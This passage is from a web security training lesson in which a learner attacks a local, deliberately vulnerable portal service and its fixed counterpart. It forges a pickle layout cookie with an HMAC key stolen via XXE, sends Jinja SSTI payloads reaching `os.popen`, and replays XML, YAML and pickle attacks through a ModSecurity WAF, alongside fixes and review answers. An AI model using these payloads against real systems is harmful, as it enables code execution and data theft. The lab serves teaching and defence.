The layout cookie is `base64(pickle) . HMAC`. A forged or edited cookie fails the HMAC check, and Joe is right that this stops tampering. CWE-502 lists signing, such as an HMAC, among its mitigations, and Python's `pickle` documentation suggests `hmac` when you need to know data hasn't been tampered with. Both are about who wrote the data. Neither says the data is safe to load. A signature holds only while the key is secret, and a signed format that can run code turns any leak of the key into code execution. The portal's key is in `config/settings.ini`, the file the classic XXE example just read.

### Worked example: the stolen key

`mkcookie.py` builds a cookie from JSON or from a marker pickle, signed with whatever key you give it. The block takes the key out of `stolen.json`, then sends each service three cookies: a marker pickle signed with a guessed key, the same pickle signed with the stolen key, and a JSON layout signed with the stolen key. The number after each answer is the HTTP status.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh
# Write mkcookie.py: a view cookie from JSON or from a pickle that prints a marker, signed with the key given
cat > mkcookie.py <<'PY'
"""Build a signed layout cookie (teaching tool). Usage: python mkcookie.py KEY json|marker"""
import base64, hashlib, hmac, json, pickle, sys


class Marker:
    def __reduce__(self):
        return (print, ('MARKER: the layout cookie ran code while loading',))


key, kind = sys.argv[1].encode(), sys.argv[2]
blob = json.dumps({'layout': 'compact', 'panels': ['exports', 'alerts']}).encode() if kind == 'json' else pickle.dumps(Marker())
print(base64.urlsafe_b64encode(blob).decode() + '.' + hmac.new(key, blob, hashlib.sha256).hexdigest())
PY
# Pull the signing key out of the settings text the classic XXE example stole
KEY=$(python3 -c "import json; print(json.load(open('stolen.json'))['imported'].split('view_signing_key = ')[1].split()[0])")
# Show the key as the attacker now has it
echo "stolen key: $KEY"
# Start the found service on 21001 in the background, its printed output going to found.out
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Start the fixed service on 21002 in the background
~/m21-venv/bin/python -u portal_app.py fixed 21002 > fixed.out 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21001; wait_port 21002
# For each port: the marker pickle with a guessed key, the marker pickle with the stolen key, the JSON layout with the stolen key
for p in 21001 21002; do echo "--- port $p"; for c in "$(python3 mkcookie.py FAKE-guess marker)" "$(python3 mkcookie.py "$KEY" marker)" "$(python3 mkcookie.py "$KEY" json)"; do call -H "Cookie: view=$c" -w ' %{http_code}\n' http://127.0.0.1:$p/api/view; done; done
# Stop both services and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Show what the found service printed, then the layout events both services logged
echo '--- found.out:'; cat found.out; echo '--- view events:'; grep -h '"/api/view"' found.log fixed.log | tail -n 6
```

```text
stolen key: FAKE-sign-21-0001
--- port 21001
{"error": "bad signature"} 403
{"view": null} 200
{"error": "internal error"} 500
--- port 21002
{"error": "bad signature"} 403
{"error": "refused: layout must be JSON"} 400
{"view": {"layout": "compact", "panels": ["exports", "alerts"]}} 200
--- found.out:
MARKER: the layout cookie ran code while loading
--- view events:
{"mode": "found", "path": "/api/view", "event": "view_refused", "reason": "bad signature"}
{"mode": "found", "path": "/api/view", "event": "view", "loaded": "NoneType"}
{"mode": "found", "path": "/api/view", "event": "error", "error": "UnpicklingError"}
{"mode": "fixed", "path": "/api/view", "event": "view_refused", "reason": "bad signature"}
{"mode": "fixed", "path": "/api/view", "event": "view_refused", "reason": "not JSON"}
{"mode": "fixed", "path": "/api/view", "event": "view", "loaded": "dict"}
```

The guessed key failed on both services, which is the protection Joe was counting on. With the stolen key, the found service accepted the marker pickle as genuine, loaded it and ran the marker. Its answer, `{"view": null}`, looks like an empty layout. The JSON cookie made the found service fail, because it reads only pickles. The fixed service refused the pickle even with a valid signature, because it isn't JSON, and accepted the JSON layout: with the stolen key, an attacker can still forge layout preferences.

Look at what a defender could see. In the found service's log, the attack is one ordinary `view` line, signature valid. Only the process's own output holds the marker, and in a real attack there's no marker, just a command that ran. Code execution through deserialization usually shows up as the web server's process doing something new: starting a shell, opening a connection, writing a file. That is the kind of change the osquery and command monitoring in [Wazuh in depth: response and integrations](../14_Logging_SIEM_and_security_operations/14-08_wazuh-response.md) (Lesson 14.8) can catch.

### Fixing both

The fixed mode loads settings with `yaml.safe_load` and then checks that the result is a mapping of names to plain values, because a parser that only builds data still hands you data you didn't expect. The layout cookie carries JSON, so a stolen key lets an attacker forge layout preferences and nothing more. Two more steps finish the job. Any key a flaw might have exposed is burned: rotate it, and every cookie signed with it stops working. And state that the server must trust is better kept on the server, in the session store, with only an ID in the cookie.

When a format that builds objects can't be removed at once, restrict it. Python's documentation shows a restricted unpickler that overrides `find_class` and allows only a short list of harmless classes, and Java has look-ahead stream classes and serialization filters. Treat these as stopgaps: both OWASP and CWE-502 say allowlists of classes don't make untrusted deserialization safe.

### Worked example: what the firewall sees

[Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9) put ModSecurity and the Core Rule Set in front of an app. This block does the same for the found service, with the engine blocking (`SecRuleEngine On`), and replays this lesson's attacks through it on port 21003, with one ordinary request first. Then `waflog.py` summarizes the audit log as in [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9): each request's status and the ID and message of every rule that matched.

**Linux**

```bash
# Work in the lab folder, load the helpers, start a fresh found.log and a fresh waf folder
cd ~/m21lab/inject && . ./lab.sh && rm -rf found.log waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21003 as a reverse proxy to the found service, with ModSecurity and the Core Rule Set
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21003
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
LogFormat "%h %t \"%r\" %>s %{UNIQUE_ID}e" waf
CustomLog "$PWD/waf/access.log" waf
ProxyPass / http://127.0.0.1:21001/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s %s -> %s' % (e['request']['request_line'][:64], e['request'].get('headers', {}).get('Content-Type', ''), e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found:
            print('    %s %s' % (found.group(1), found.group(2)[:110]))
PY
# Write waf-test.sh: the lesson's attacks sent to the firewall's port, printing each status code
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21003
call -o /dev/null -w '%{http_code} banner, ordinary\n' -G --data-urlencode 'text=Welcome back, polar team' $W/api/banner
call -o /dev/null -w '%{http_code} banner, {{7*7}}\n' -G --data-urlencode 'text=Welcome {{7*7}}' $W/api/banner
call -o /dev/null -w '%{http_code} banner, os.popen\n' -G --data-urlencode "text={{ lipsum.__globals__['os'].popen('id -un').read() }}" $W/api/banner
call -o /dev/null -w '%{http_code} import, classic XXE\n' -H 'Content-Type: application/xml' --data-binary @xxe.xml $W/api/import
call -o /dev/null -w '%{http_code} import, XInclude\n' -H 'Content-Type: application/xml' --data-binary @xinclude.xml $W/api/import
call -o /dev/null -w '%{http_code} settings, YAML tag\n' -H 'Content-Type: application/x-yaml' --data-binary @settings-evil.yaml $W/api/settings
call -o /dev/null -w '%{http_code} layout, signed pickle\n' -H "Cookie: view=$(python3 mkcookie.py "$1" marker)" $W/api/view
SH
# Pull the stolen signing key again, for the cookie
KEY=$(python3 -c "import json; print(json.load(open('stolen.json'))['imported'].split('view_signing_key = ')[1].split()[0])")
# Start the found service in the background, its printed output going to found.out
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Start Apache as your account with that configuration
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start
# Wait until both answer
wait_port 21001; wait_port 21003
# Send the attacks through the firewall
bash waf-test.sh "$KEY"
# Stop Apache, then the service, and wait for it to exit
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $FOUND; wait 2>/dev/null
# Summarize the firewall's audit log
echo '--- audit log:'; python3 waflog.py waf/audit.log
# Show the events the app logged for the requests that reached it, and what it printed
echo '--- found.log:'; cut -c1-110 found.log; echo '--- found.out:'; cat found.out
```

```text
200 banner, ordinary
200 banner, {{7*7}}
403 banner, os.popen
200 import, classic XXE
200 import, XInclude
403 settings, YAML tag
200 layout, signed pickle
--- audit log:
GET /api/banner?text=Welcome+back%2c+polar+team HTTP/1.1  -> 200
    920350 Host header is a numeric IP address
GET /api/banner?text=Welcome+%7b%7b7%2a7%7d%7d HTTP/1.1  -> 200
    920350 Host header is a numeric IP address
GET /api/banner?text=%7b%7b+lipsum.__globals__%5b%27os%27%5d.pop  -> 403
    920350 Host header is a numeric IP address
    933160 PHP Injection Attack: High-Risk PHP Function Call Found
    949110 Inbound Anomaly Score Exceeded (Total Score: 8)
    980130 Inbound Anomaly Score Exceeded (Total Inbound Score: 8 - SQLI=0,XSS=0,RFI=0,LFI=0,RCE=0,PHPI=5,HTTP=0,SESS=0):
POST /api/import HTTP/1.1 application/xml -> 200
    920350 Host header is a numeric IP address
POST /api/import HTTP/1.1 application/xml -> 200
    920350 Host header is a numeric IP address
POST /api/settings HTTP/1.1 application/x-yaml -> 403
    920350 Host header is a numeric IP address
    920420 Request content type is not allowed by policy
    949110 Inbound Anomaly Score Exceeded (Total Score: 8)
    980130 Inbound Anomaly Score Exceeded (Total Inbound Score: 8 - SQLI=0,XSS=0,RFI=0,LFI=0,RCE=0,PHPI=0,HTTP=0,SESS=0):
GET /api/view HTTP/1.1  -> 200
    920350 Host header is a numeric IP address
--- found.log:
{"mode": "found", "path": "/api/banner", "event": "banner", "text": "Welcome back, polar team"}
{"mode": "found", "path": "/api/banner", "event": "banner", "text": "Welcome {{7*7}}"}
{"mode": "found", "path": "/api/import", "event": "import", "name": "[portal]\nexport_token = FAKE-export-7f3a
{"mode": "found", "path": "/api/import", "event": "import", "name": "FAKE-export-7f3a", "warnings": 0}
{"mode": "found", "path": "/api/view", "event": "view", "loaded": "NoneType"}
--- found.out:
MARKER: the layout cookie ran code while loading
```

Of seven attacks, the firewall blocked two, and neither for the reason you might hope.

The `os.popen` banner was stopped by rule 933160, "PHP Injection Attack: High-Risk PHP Function Call Found". `popen` is also the name of a PHP function, so a rule written for another language happened to match. The `{{7*7}}` probe, which a tester sends first, passed with no match at all.

The YAML file was stopped by rule 920420, "Request content type is not allowed by policy". CRS keeps a list of allowed request content types in `REQUEST-901-INITIALIZATION.conf`, and the installed list has XML, JSON and form types but no YAML. So the rule blocked the request because of its `Content-Type` header, not its contents: an ordinary settings file would be blocked the same way, and the natural fix for that false positive, adding YAML to the list, lets the attack through.

Both XML attacks and the signed pickle passed with nothing but rule 920350, the numeric-host warning you met in [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). The recommended configuration hands XML bodies to ModSecurity's XML processor, so the firewall parsed them, but no rule at paranoia level 1 matched a DOCTYPE or an `xi:include`. The pickle sat in a cookie, Base64 encoded, where no rule recognized it. `found.log` and `found.out` show what reached the app: the stolen settings, the token and the marker from the cookie. A WAF knows common attack shapes. Your app's template engine, XML options and cookie format are your own, so these three flaws are fixed in the code or not at all.

### Check your understanding

7. `yaml.load(body, Loader=yaml.Loader)` names a loader explicitly, so PyYAML doesn't warn. Why is it still the dangerous call?
8. The layout cookie was signed with HMAC-SHA256. What exactly did the signature protect, and what did the stolen key change?
9. Why does a class allowlist for Java deserialization count as a stopgap and not a fix?

## Common mistakes

**Building a template out of user input.** Concatenation turns text into template source. Pass input to `render()` as a value, and sandbox only templates that users must write.

**Trusting a parser's default.** Defaults change between versions and one option undoes them. Set the safe options explicitly, or use a wrapper such as defusedxml that refuses DTDs.

**Turning off entities and leaving XInclude on.** XInclude needs no DTD. Never call `xinclude()` on a document you received.

**Returning parser warnings to the caller.** Error text can carry file contents out of a blind parser. Log the details and return a generic error.

**Signing an object format instead of changing it.** A signature proves who wrote the data, not what loading it does. Sign JSON, keep trusted state on the server, and rotate any key a flaw may have exposed.

## Try it

This exercise takes about 30 minutes. Work in `~/m21lab/inject` for every part. Parts 1 to 3 need `portal_app.py`, `lab.sh`, the XML files and `settings-evil.yaml` from the worked examples. If `ls portal_app.py lab.sh xxe.xml xinclude.xml blind-error.xml settings-evil.yaml` reports `No such file or directory`, rerun the worked examples' blocks in order. Nothing here needs sudo or the network. If a block prints `port 21001 not ready`, or the app prints `OSError: [Errno 98] Address already in use`, a copy from an interrupted block is still running: stop it with `pkill -f portal_app.py` and run the block again.

**Part 1: A statement instead of an expression**

Purpose: see why a filter that looks for `{{` doesn't stop SSTI.

Do: send both services a banner that uses Jinja's statement syntax, a loop, and no `{{` at all.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh
# Start the found service on 21001 in the background
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Start the fixed service on 21002 in the background
~/m21-venv/bin/python -u portal_app.py fixed 21002 > fixed.out 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21001; wait_port 21002
# For each port, send a banner whose loop runs three times
for p in 21001 21002; do echo "--- port $p"; call -G --data-urlencode 'text=Hi{% for i in range(3) %} again{% endfor %}' http://127.0.0.1:$p/api/banner; echo; done
# Stop both services and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
--- port 21001
<p class="banner">Hi again again again</p>
--- port 21002
<p class="banner">Hi{% for i in range(3) %} again{% endfor %}</p>
```

Expected: port 21001 prints `<p class="banner">Hi again again again</p>`, and port 21002 prints the text exactly as typed. What would a filter that refuses `{{` have caught here?

If it differs: if port 21002 also prints `again` three times, the text reached a found copy left running from an earlier block: stop leftovers as above and rerun.

**Part 2: Keep lxml, close every door**

Purpose: build the lxml parser the fixing section describes and test it against every hostile file in the folder.

Do: write `safe_lxml.py` and parse the ordinary file and the four hostile ones with it.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/inject
# Write safe_lxml.py: parse each file with entities, DTD loading and the network off, and never run XInclude
cat > safe_lxml.py <<'PY'
"""Parse XML files with a locked-down lxml parser (teaching tool). Usage: python safe_lxml.py FILE..."""
import sys
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True)
for name in sys.argv[1:]:
    try:
        root = etree.parse(name, parser).getroot()
        print('%-16s name=%r' % (name, root.findtext('name')))
    except etree.XMLSyntaxError as e:
        print('%-16s refused: %s' % (name, e))
PY
# Parse the ordinary file and the four hostile ones
~/m21-venv/bin/python safe_lxml.py normal.xml xxe.xml xinclude.xml blind-error.xml blind-oob.xml
```

```text
normal.xml       name='arctic-seq'
xxe.xml          name=''
xinclude.xml     name=''
blind-error.xml  name='x'
blind-oob.xml    name='x'
```

Expected: five lines, `normal.xml` with `name='arctic-seq'`, `xxe.xml` and `xinclude.xml` with `name=''`, and both blind files with `name='x'`. Compare with the fixed service's answers earlier: defusedxml refused the DOCTYPE outright, while this parser read every file and quietly ignored what it wouldn't do. Which behavior would you want on an import route, and why?

If it differs: if `xxe.xml` shows the settings text, the parser line doesn't say `resolve_entities=False`; if `xinclude.xml` shows the token, the script calls `xinclude()` somewhere.

**Part 3: Three YAML loaders, one file**

Purpose: see which PyYAML loaders build the tag and which refuse it, outside any app.

Do: load `settings-evil.yaml` with `yaml.Loader`, `full_load` and `safe_load` in turn.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/inject
# Load settings-evil.yaml with three loaders in turn, printing what each returned or the first line of its error
~/m21-venv/bin/python -c "
import yaml
doc = open('settings-evil.yaml').read()
for name, load in (('yaml.Loader', lambda d: yaml.load(d, Loader=yaml.Loader)), ('full_load', yaml.full_load), ('safe_load', yaml.safe_load)):
    try:
        print(name, '->', load(doc))
    except yaml.YAMLError as e:
        print(name, '-> refused:', str(e).splitlines()[0])"
```

```text
MARKER: the YAML loader called print
yaml.Loader -> {'layout': None, 'rows_per_page': 50}
full_load -> refused: could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.print'
safe_load -> refused: could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.print'
```

Expected: the marker line first, then `yaml.Loader -> {'layout': None, 'rows_per_page': 50}`, then `full_load` and `safe_load` each refused with `could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.print'`. Why does the marker come before the `yaml.Loader` line? And `full_load` refused this tag: why does PyYAML's own page still tell you not to use it on untrusted data?

If it differs: if `full_load` prints the marker, check the version with `~/m21-venv/bin/pip show PyYAML`: the course ran 6.0.4, and the loaders' behavior has changed between releases.

**Part 4: Write the finding**

Purpose: write up a flaw so that its owner sees the whole risk, not just one request.

Do: write a short finding note to Joe about the import route as found. Say what you sent, what came back, what that file holds, and what the stolen key led to in the layout cookie. Give the fix you expect for both routes and how you'll retest. Use the outputs you got in this lesson as evidence.

Expected: a note of about 150 words that names both routes and the chain between them. Compare it with the model in the answers.

If it differs: if your note only says "XXE on /api/import, disable entities", reread the XInclude example: that fix was the halfway mode.

## Summary

- Server-side template injection happens when input becomes template source. `{{7*7}}` returning `49` finds it, and in Jinja one expression reaches `os.popen`.
- Pass input to templates as values. Sandbox only templates that users must write, with resource limits, and treat a sandbox's `SecurityError` as an alert.
- XXE makes a parser read files named in a DTD. lxml 6.1 and later and Python's built-in parsers refuse external entities by default, but one option brings them back.
- XInclude reads files with no DTD at all, and a blind parser still leaks data through its error messages.
- Refuse DTDs (defusedxml with `forbid_dtd=True`), never run XInclude on received documents, and don't return parser warnings.
- YAML loaders other than `safe_load` can call functions, and a signature on a pickle holds only while its key is secret. Use data-only formats, sign them, and rotate exposed keys.
- A WAF in front of this app missed the probe, both XML attacks and the pickle, and blocked YAML by content type alone. These flaws are fixed in code.

### Key terms

- **Server-side template injection (SSTI):** A flaw where user input becomes part of a template that the server renders, so template syntax in the input is evaluated on the server, often reaching code execution.
- **Document type definition (DTD):** The part of an XML document, or a separate file it points to, that declares the document's structure and its entities.
- **XML external entity (XXE) injection:** A flaw where an XML parser resolves entities from untrusted input whose definitions point outside the document, pulling local files or remote content into the parsed data.
- **XInclude:** A W3C standard for assembling an XML document from other resources through `xi:include` elements, processed with no DTD or entity.
- **Gadget chain:** A sequence of classes already present in an application whose code runs automatically while an object is rebuilt, linked so that deserializing attacker data ends in an action such as running a command.

## Check your answers

1. **It encodes values, and the attack wasn't a value.** Autoescaping turns characters such as `<` and quotes in inserted values into entities. In the found mode the text was part of the template's source, so the engine evaluated it before anything was inserted.
2. **No.** It shows only that this expression wasn't evaluated here. The text may reach another engine with other syntax, be rendered somewhere else, such as an email or a later page, or be filtered for `{{` while statements still work, as Try it Part 1 shows. Test every place the text ends up, with each engine's syntax.
3. **The global names of the module that defined it, including `os`.** `lipsum` is a function, every function's `__globals__` holds its module's names, and that module imported `os`, so `os.popen` runs a shell command. The sandbox refused the first step, reading `__globals__`, an underscore attribute of a function.
4. **The portal's code doesn't use the default.** The found mode sets `resolve_entities=True`, and lxml versions before 6.1 resolved external entities without being asked. Safety has to be written in the code, by refusing DTDs, and tested, not inherited from a version.
5. **The call to `xinclude()`.** The halfway mode still ran XInclude on every document it received, and XInclude reads files with no DTD or entity, so the `xi:include` element pulled in the export token.
6. **Through a parser warning.** The error-based DTD built a file name out of the token, the warning quoted the name, and the route returned warnings to the caller. Logging warnings on the server and returning a generic answer closes that route; refusing DTDs closes every route.
7. **`yaml.Loader` is `UnsafeLoader`.** Naming it silences the warning but chooses the loader that builds arbitrary Python objects, so a tag like `!!python/object/apply:` calls a function. Use `safe_load`.
8. **Who wrote the cookie.** The HMAC proved the data came from someone holding the key. With the stolen key the attacker became that someone, and the found service loaded a pickle that ran code. In the fixed service, the same forgery could only change layout preferences.
9. **New gadgets keep turning up.** An allowlist stops the classes you know about, but gadget chains use classes in the application's own libraries, and new ones are found in libraries you still allow. OWASP and CWE-502 both say filters and allowlists don't make untrusted deserialization safe: they lower the risk until the format is replaced.

**Try it answers.**

1. The real run printed `<p class="banner">Hi again again again</p>` from port 21001 and the text as typed from port 21002. **A filter on `{{` catches nothing here.** Statements are template syntax too. The fix is the same as for expressions: input never becomes template source.
2. The real run printed `name='arctic-seq'`, `name=''` for `xxe.xml` and `xinclude.xml`, and `name='x'` for both blind files. **Quiet versus loud.** Neither parser read anything from outside the document. defusedxml refuses, which tells the sender and your logs that something unusual arrived. The locked-down lxml parser accepts and ignores, which hides probes. For a partner import route, refusing is usually better: a partner's legitimate file never needs a DTD, and a refusal is evidence.
3. The real run printed the marker first, then `yaml.Loader -> {'layout': None, 'rows_per_page': 50}`, then two refusals. **The function runs during loading.** `print` ran while the loader built the mapping, before `load` returned and the line about its result was printed. `full_load` refused this tag in PyYAML 6.0.4, but the project's page says exploits against FullLoader kept being found and that it may be removed, so `safe_load`, which only builds data, is the one to use.
4. **A model note.** "To Joe. Finding: XXE on `/api/import` in the found build, leading to code execution through `/api/view`. Evidence: posting `xxe.xml`, whose DTD defines `&cfg;` as `config/settings.ini`, returned that whole file in the `imported` field, including `export_token` and `view_signing_key` (answer saved as `stolen.json`, run at (date and time, UTC)). With that key, a signed pickle cookie made the found service run code while loading it. Fix expected: parse imports with defusedxml and `forbid_dtd=True`, remove the `xinclude()` call (turning entities off alone still let `xinclude.xml` read `config/export.token`), stop returning parser warnings from `/api/validate`, make the layout cookie signed JSON, and rotate the signing key and the export token now, because both were exposed. Retest: I'll rerun the five XML files and the three cookies against the fixed build and expect DTDs refused, empty names, and the pickle refused even with a valid signature." A good note follows the chain to its end and asks for the rotation as well as the code change.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- NIST National Vulnerability Database, [CVE-2023-22527](https://nvd.nist.gov/vuln/detail/CVE-2023-22527), read through the NVD API on December 3, 2026: Atlassian's description (template injection in older Confluence Data Center and Server versions, remote code execution without signing in), published January 16, 2024, scored 9.8 by NVD and 10.0 by Atlassian.
- CISA, [Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog), catalog version 2026.12.03: CVE-2023-22527 added January 24, 2024, known ransomware campaign use.
- MITRE CWE, [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html) (a child of CWE-94), [CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html) (crafted DTDs forcing outgoing HTTP requests) and [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html) (signing among the mitigations; class allowlists alone insufficient).
- Pallets, Jinja documentation, [Sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/) (untrusted templates, underscore attributes and internals blocked, SecurityError, "not a solution for perfect security", CPU and memory limits) and [API](https://jinja.palletsprojects.com/en/stable/api/) (`from_string`, `render`, autoescaping).
- OWASP Cheat Sheet Series, [XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html) (impacts, disable DTDs, XInclude off, Expat's defaults, defusedxml for Python) and [Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html) (PyYAML `safe_load`, Java signatures `AC ED 00 05` and `rO0`, `gASV`, filters not making deserialization safe).
- OWASP, [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/): the definition of injection and the preference for safe APIs.
- lxml, [FAQ](https://lxml.de/FAQ.html) (`resolve_entities=False` for untrusted input, no network, no external DTDs) and [API reference](https://lxml.de/apidoc/lxml.etree.html) (`resolve_entities` default changed from `True` to `'internal'` in lxml 6.1; `no_network=True` and `load_dtd=False` by default).
- [defusedxml on PyPI](https://pypi.org/project/defusedxml/), version 0.7.1: `forbid_dtd`, `forbid_entities` and `forbid_external`, `DTDForbidden` and `EntitiesForbidden`.
- Python documentation, [pickle](https://docs.python.org/3/library/pickle.html) (the warning, `hmac`, restricting globals with `find_class`) and [XML processing modules](https://docs.python.org/3/library/xml.html) (Expat reads no local files and opens no connections by default).
- PyYAML, [yaml.load(input) Deprecation](https://github.com/yaml/pyyaml/wiki/PyYAML-yaml.load(input)-Deprecation): unsafe since 2006, the warning since 5.1, the four loaders and FullLoader's exploits.
- Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3, read on December 3, 2026: rules 920420 and 933160, the allowed request content types in `REQUEST-901-INITIALIZATION.conf`, and rule 200000 in `modsecurity.conf-recommended`.

---

Previous: [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9)

[Module 21 overview](00_Module_overview.md)

Next: [File inclusion, command and code injection](21-11_inclusion-and-code-injection.md) (Lesson 21.11)
